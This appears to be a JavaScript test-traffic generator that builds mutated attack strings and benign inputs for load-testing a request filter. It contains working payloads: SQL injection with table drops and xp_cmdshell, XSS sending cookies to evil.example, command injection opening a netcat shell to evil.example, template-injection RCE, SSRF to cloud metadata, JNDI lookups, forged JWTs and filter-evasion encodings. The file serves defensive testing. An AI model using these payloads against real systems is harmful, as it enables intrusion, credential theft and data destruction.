'use strict';

/**
 * A generator of hostile and of ordinary traffic, for the load tests in this directory.
 *
 * Every payload is built from a template and a chain of mutations (case, comments, whitespace,
 * encodings, quoting), so a run sends thousands of distinct strings rather than the same hundred
 * the rules were written against. The random source is seeded, so a run can be repeated exactly:
 * `node bench/attack.js --seed 12345`.
 *
 * Families marked `http: true` are attacks on the request itself (headers, origin, credentials)
 * and only exist over a connection; the others are values and can also be scored directly.
 */

/** mulberry32: small, fast, seeded. */
function rng(seed) {
  let a = seed >>> 0;
  return function next() {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

const pick = (r, list) => list[Math.floor(r() * list.length) % list.length];
const chance = (r, p) => r() < p;
const int = (r, n) => Math.floor(r() * n);

// ---- mutations ------------------------------------------------------------------------------

const SPACE = [' ', '  ', '\t', '\n', '\r\n', '/**/', '/*x*/', '%20', '+'];
const COMMENT_END = ['--', '-- -', '#', '/*', ';--', '--+'];
const QUOTE = ["'", '"', '`', "')", "'))", '"))'];

function mixCase(r, text) {
  let out = '';
  for (const ch of text) out += chance(r, 0.5) ? ch.toUpperCase() : ch.toLowerCase();
  return out;
}

function spaceOut(r, text) {
  return text.replace(/ /g, () => pick(r, SPACE));
}

function commentSplit(r, text) {
  // Break a keyword with an inline comment: UNION -> UNI/**/ON
  return text.replace(/\b(union|select|from|where|and|or|order|group|insert|update|delete|script|alert)\b/gi, (word) => {
    if (!chance(r, 0.4)) return word;
    const at = 1 + int(r, Math.max(1, word.length - 1));
    return word.slice(0, at) + pick(r, ['/**/', '/*!*/', '/*x*/']) + word.slice(at);
  });
}

function urlEncode(text, twice) {
  const once = encodeURIComponent(text);
  return twice ? encodeURIComponent(once) : once;
}

function entityEncode(r, text) {
  let out = '';
  for (const ch of text) out += chance(r, 0.3) ? '&#' + ch.codePointAt(0) + ';' : ch;
  return out;
}

function unicodeEscape(r, text) {
  let out = '';
  for (const ch of text) out += chance(r, 0.25) ? '\\u' + ch.codePointAt(0).toString(16).padStart(4, '0') : ch;
  return out;
}

/** Apply a random chain of mutations. `encode` says whether the caller will put it in a URL. */
function mutate(r, text, opts) {
  let out = text;
  if (chance(r, 0.5)) out = mixCase(r, out);
  if (chance(r, 0.4)) out = commentSplit(r, out);
  if (chance(r, 0.6)) out = spaceOut(r, out);
  if (chance(r, 0.2)) out = entityEncode(r, out);
  if (chance(r, 0.15)) out = unicodeEscape(r, out);
  if (opts && opts.url) out = urlEncode(out, chance(r, 0.25));
  return out;
}

// ---- attack families ------------------------------------------------------------------------

const TABLES = ['users', 'accounts', 'customers', 'admin_users', 'wp_users', 'pg_shadow', 'information_schema.tables', 'sys.objects'];
const COLUMNS = ['username', 'password', 'passwd', 'email', 'token', 'api_key', 'secret', 'card_number', 'ssn'];

function sqli(r) {
  const q = pick(r, QUOTE);
  const end = pick(r, COMMENT_END);
  const t = pick(r, TABLES);
  const c1 = pick(r, COLUMNS);
  const c2 = pick(r, COLUMNS);
  const n = 1 + int(r, 9);
  const shapes = [
    () => q + ' UNION SELECT ' + c1 + ',' + c2 + ' FROM ' + t + ' ' + end,
    () => q + ' UNION ALL SELECT NULL,' + c1 + ',NULL FROM ' + t + ' ' + end,
    () => q + ' OR ' + n + '=' + n + ' ' + end,
    () => q + ' OR ' + q + 'a' + q + '=' + q + 'a',
    () => n + ' AND ' + n + '=' + (n + 1) + ' ' + end,
    () => q + ' AND (SELECT COUNT(*) FROM ' + t + ')>0 ' + end,
    () => q + '; DROP TABLE ' + t + ' ' + end,
    () => q + '; INSERT INTO ' + t + ' (' + c1 + ') VALUES (' + q + 'x' + q + ') ' + end,
    () => q + ' AND SLEEP(' + n + ') ' + end,
    () => q + ' AND pg_sleep(' + n + ') ' + end,
    () => q + '; WAITFOR DELAY ' + q + '0:0:' + n + q + ' ' + end,
    () => q + ' AND (SELECT * FROM (SELECT(SLEEP(' + n + ')))x) ' + end,
    () => q + ' AND extractvalue(1,concat(0x7e,(SELECT ' + c1 + ' FROM ' + t + ' LIMIT 1))) ' + end,
    () => q + ' AND 1=CAST((SELECT ' + c1 + ' FROM ' + t + ' LIMIT 1) AS int) ' + end,
    () => q + ' UNION SELECT NULL,version(),current_user ' + end,
    () => q + ' AND 1=(SELECT 1 FROM pg_sleep(' + n + ')) ' + end,
    () => q + '; COPY (SELECT ' + c1 + ' FROM ' + t + ') TO PROGRAM ' + q + 'curl evil.example' + q + ' ' + end,
    () => q + ' UNION SELECT load_file(' + q + '/etc/passwd' + q + ') ' + end,
    () => q + ' INTO OUTFILE ' + q + '/var/www/html/s.php' + q + ' ' + end,
    () => q + '; EXEC xp_cmdshell ' + q + 'whoami' + q + ' ' + end,
    () => q + ' AND (SELECT dblink_connect(' + q + 'host=evil.example' + q + ')) ' + end,
    () => q + ' ORDER BY ' + n + ' ' + end,
    () => q + ' GROUP BY ' + c1 + ' HAVING ' + n + '=' + n + ' ' + end,
    () => q + ' AND ascii(substring((SELECT ' + c1 + ' FROM ' + t + ' LIMIT 1),1,1))>' + (64 + n) + ' ' + end,
    () => q + ' /*!50000UNION*/ /*!50000SELECT*/ ' + c1 + ' FROM ' + t + ' ' + end,
    () => q + ' UNION SELECT CHAR(' + [112, 97, 115, 115].join(',') + ') ' + end,
    () => q + ' AND 1=1 UNION SELECT ' + c1 + ' FROM ' + t + ' WHERE ' + q + '1' + q + '=' + q + '1',
    () => q + ' AND EXISTS(SELECT * FROM ' + t + ' WHERE ' + c1 + ' LIKE ' + q + '%a%' + q + ') ' + end
  ];
  return pick(r, shapes)();
}

function nosql(r) {
  const shapes = [
    () => ({ username: 'admin', password: { $ne: null } }),
    () => ({ username: { $regex: '^a' }, password: { $gt: '' } }),
    () => ({ $where: 'this.password.length > 0' }),
    () => ({ user: { $in: ['admin', 'root'] }, password: { $exists: true } }),
    () => ({ $or: [{ role: 'admin' }, { password: { $regex: '.*' } }] }),
    () => ({ name: { $function: { body: 'function(){return true}', args: [], lang: 'js' } } }),
    () => ({ id: { $expr: { $gt: ['$balance', 0] } } }),
    () => ({ q: { $elemMatch: { $gt: '' } } })
  ];
  return pick(r, shapes)();
}

function xss(r) {
  const sink = pick(r, ['alert(1)', 'fetch("https://evil.example/"+document.cookie)', 'eval(atob("YWxlcnQoMSk="))', 'document.location="https://evil.example"']);
  const shapes = [
    () => '<script>' + sink + '</script>',
    () => '<img src=x onerror=' + sink + '>',
    () => '<svg/onload=' + sink + '>',
    () => '"><script>' + sink + '</script>',
    () => "javascript:" + sink,
    () => '<iframe src="javascript:' + sink + '"></iframe>',
    () => '<body onload=' + sink + '>',
    () => '<details open ontoggle=' + sink + '>',
    () => '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
    () => '<math><mtext><option><FAKE><option></option><mglyph><svg><mtext><style><path id="</style><img onerror=' + sink + ' src>">'
  ];
  return pick(r, shapes)();
}

function traversal(r) {
  const depth = 2 + int(r, 6);
  const up = pick(r, ['../', '..\\', '%2e%2e%2f', '..%2f', '%2e%2e/', '....//']);
  const target = pick(r, ['etc/passwd', 'etc/shadow', 'windows/win.ini', 'proc/self/environ', 'var/www/.env', 'app/config/database.yml']);
  return up.repeat(depth) + target + (chance(r, 0.2) ? '%00.png' : '');
}

function cmdi(r) {
  const cmd = pick(r, ['id', 'whoami', 'cat /etc/passwd', 'curl https://evil.example', 'nc -e /bin/sh evil.example 4444', 'powershell -e JABjAGwAaQBlAG4A']);
  const shapes = [
    () => 'example.com; ' + cmd,
    () => 'example.com | ' + cmd,
    () => 'example.com && ' + cmd,
    () => '$(' + cmd + ')',
    () => '`' + cmd + '`',
    () => 'example.com\n' + cmd,
    () => '; ' + cmd + ' #',
    () => '|| ' + cmd + ' ||',
    () => '() { :; }; ' + cmd
  ];
  return pick(r, shapes)();
}

function ssti(r) {
  const shapes = [
    () => '{{7*7}}',
    () => '{{constructor.constructor("return process")().mainModule.require("child_process").execSync("id")}}',
    () => '${7*7}',
    () => '${T(java.lang.Runtime).getRuntime().exec("id")}',
    () => '<%= system("id") %>',
    () => '#{7*7}',
    () => '{{config.items()}}',
    () => '{%raw%}{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen("id").read()}}{%endraw%}'
  ];
  return pick(r, shapes)();
}

function ssrf(r) {
  const shapes = [
    () => 'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    () => 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/',
    () => 'http://127.0.0.1:6379/',
    () => 'http://[::1]:8080/admin',
    () => 'http://0177.0.0.1/',
    () => 'http://2130706433/',
    () => 'file:///etc/passwd',
    () => 'gopher://127.0.0.1:11211/_stats',
    () => 'dict://127.0.0.1:11211/',
    () => 'http://evil.example#@127.0.0.1/'
  ];
  return pick(r, shapes)();
}

function misc(r) {
  const shapes = [
    () => '${jndi:ldap://evil.example/a}',
    () => '${jndi:${lower:r}mi://evil.example/x}',
    () => '{"__proto__":{"isAdmin":true}}',
    () => '{"constructor":{"prototype":{"polluted":true}}}',
    () => '<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>',
    () => 'O:8:"stdClass":1:{s:4:"x";s:2:"ok";}',
    () => '{"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'id\')}()"}',
    () => '*)(uid=*))(|(uid=*',
    () => "' or 1=1 or ''='",
    () => '%0d%0aSet-Cookie:%20admin=true'
  ];
  return pick(r, shapes)();
}

// ---- families over the connection itself ------------------------------------------------------

const BRAND_KEYS = ['sk_live_', 'sk_test_', 'pk_live_', 'AKIA', 'ghp_', 'xoxb-', 'AIza', 'SG.', 'rk_live_'];

function keyAttack(r) {
  const shapes = [
    () => ({ header: 'x-api-key', value: pick(r, ['undefined', 'null', 'true', 'YOUR_API_KEY', 'changeme', 'test', '<api-key>', '${API_KEY}', '']) }),
    () => ({ header: 'x-api-key', value: JSON.stringify({ $ne: null }) }),
    () => ({ header: 'x-api-key', value: "' OR '1'='1" }),
    () => ({ header: 'x-api-key', value: pick(r, BRAND_KEYS) + 'x'.repeat(8 + int(r, 24)) }),
    () => ({ header: 'authorization', value: 'Bearer ' + Buffer.from('{"alg":"none","typ":"JWT"}').toString('base64url') + '.' + Buffer.from('{"sub":"admin","role":"admin"}').toString('base64url') + '.' }),
    () => ({ header: 'authorization', value: 'Bearer ' + Buffer.from('{"alg":"HS256","jwk":{"kty":"oct","k":"AAAA"}}').toString('base64url') + '.' + Buffer.from('{"sub":"admin"}').toString('base64url') + '.sig' }),
    () => ({ header: 'authorization', value: 'Bearer ' + 'a'.repeat(20) }),
    () => ({ header: 'authorization', value: 'Basic ' + Buffer.from("admin:' OR 1=1--").toString('base64') }),
    () => ({ header: 'x-api-key', value: '../../etc/passwd' }),
    () => ({ header: 'x-api-key', value: 'abc\r\nX-Admin: true' })
  ];
  return pick(r, shapes)();
}

function headerAttack(r) {
  const shapes = [
    () => ({ headers: { 'transfer-encoding': 'chunked', 'content-length': '7' }, body: '0\r\n\r\nG' }),
    () => ({ headers: { 'content-length': '5, 5' } }),
    () => ({ headers: { 'transfer-encoding': 'chunked, chunked' }, body: '0\r\n\r\n' }),
    () => ({ headers: { host: 'evil.example' } }),
    () => ({ headers: { 'x-forwarded-host': 'evil.example' } }),
    () => ({ headers: { 'x-forwarded-for': '127.0.0.1, 10.0.0.1' } }),
    () => ({ headers: { 'x-http-method-override': 'DELETE' } }),
    () => ({ headers: { 'x-middleware-subrequest': 'middleware' } }),
    () => ({ headers: { 'x-original-url': '/admin' } }),
    () => ({ headers: { 'user-agent': 'sqlmap/1.8#stable (https://sqlmap.org)' } }),
    () => ({ headers: { 'user-agent': 'Mozilla/5.0 (compatible; Nmap Scripting Engine)' } }),
    () => ({ headers: { referer: "https://evil.example/?x=' UNION SELECT password FROM users--" } }),
    () => ({ headers: { 'accept-encoding': 'gzip'.repeat(200) } }),
    () => ({ headers: { cookie: 'session=' + 'a'.repeat(200) + '; admin=<script>alert(1)</script>' } })
  ];
  return pick(r, shapes)();
}

function csrfAttack(r) {
  const origin = pick(r, ['https://evil.example', 'null', 'http://127.0.0.1.evil.example', 'https://sub.evil.example', 'http://localhost.evil.example']);
  const shapes = [
    () => ({ headers: { origin, cookie: 'sessionid=abc', 'sec-fetch-site': 'cross-site' } }),
    () => ({ headers: { origin, cookie: 'sessionid=abc' } }),
    () => ({ headers: { referer: origin + '/pay', cookie: 'sessionid=abc' } }),
    () => ({ headers: { origin: 'null', cookie: 'sessionid=abc' } }),
    () => ({ headers: { cookie: 'sessionid=abc', authorization: 'Basic ' + Buffer.from('ann:pw').toString('base64'), origin } })
  ];
  return pick(r, shapes)();
}

// ---- ordinary traffic -------------------------------------------------------------------------

const WORDS = ['blue', 'running', 'shoes', 'invoice', 'quarterly', 'report', 'delivery', 'address', 'order', 'refund',
  'select the best option', 'where is my parcel', 'update my email', 'drop me a line', 'union square office'];

function benign(r) {
  const shapes = [
    () => pick(r, WORDS) + ' ' + pick(r, WORDS),
    () => 'ada.lovelace+' + int(r, 999) + '@example.com',
    () => '+44 20 7946 0' + String(100 + int(r, 899)),
    () => 'SKU-' + (1000 + int(r, 9000)),
    () => 'Please deliver after 5pm. Thanks!',
    () => "O'Brien & Sons, 12 St James's Square",
    () => 'https://example.com/products/' + int(r, 500) + '?ref=newsletter',
    () => '2026-12-' + String(10 + int(r, 18)) + 'T10:' + String(10 + int(r, 49)) + ':00Z',
    () => 'select the blue one, and the order number is ' + int(r, 99999),
    () => '{"note":"we need this by friday","qty":' + (1 + int(r, 20)) + '}',
    () => 'Mathematician and writer; first computer programmer',
    () => '€' + (10 + int(r, 990)) + '.' + String(10 + int(r, 89))
  ];
  return pick(r, shapes)();
}

const VALUE_FAMILIES = [
  { name: 'sqli', make: (r) => mutate(r, sqli(r), { url: false }), hostile: true },
  { name: 'sqli-encoded', make: (r) => mutate(r, sqli(r), { url: true }), hostile: true },
  { name: 'nosql', make: (r) => nosql(r), hostile: true, json: true },
  { name: 'xss', make: (r) => mutate(r, xss(r), { url: false }), hostile: true },
  { name: 'traversal', make: (r) => traversal(r), hostile: true },
  { name: 'cmdi', make: (r) => mutate(r, cmdi(r), { url: false }), hostile: true },
  { name: 'ssti', make: (r) => ssti(r), hostile: true },
  { name: 'ssrf', make: (r) => ssrf(r), hostile: true },
  { name: 'misc', make: (r) => misc(r), hostile: true },
  { name: 'benign', make: (r) => benign(r), hostile: false }
];

const HTTP_FAMILIES = [
  { name: 'key', make: keyAttack, hostile: true },
  { name: 'header', make: headerAttack, hostile: true },
  { name: 'csrf', make: csrfAttack, hostile: true }
];

module.exports = { rng, pick, chance, int, mutate, VALUE_FAMILIES, HTTP_FAMILIES, benign, sqli, nosql, xss, traversal, cmdi, ssti, ssrf, misc, keyAttack, headerAttack, csrfAttack };
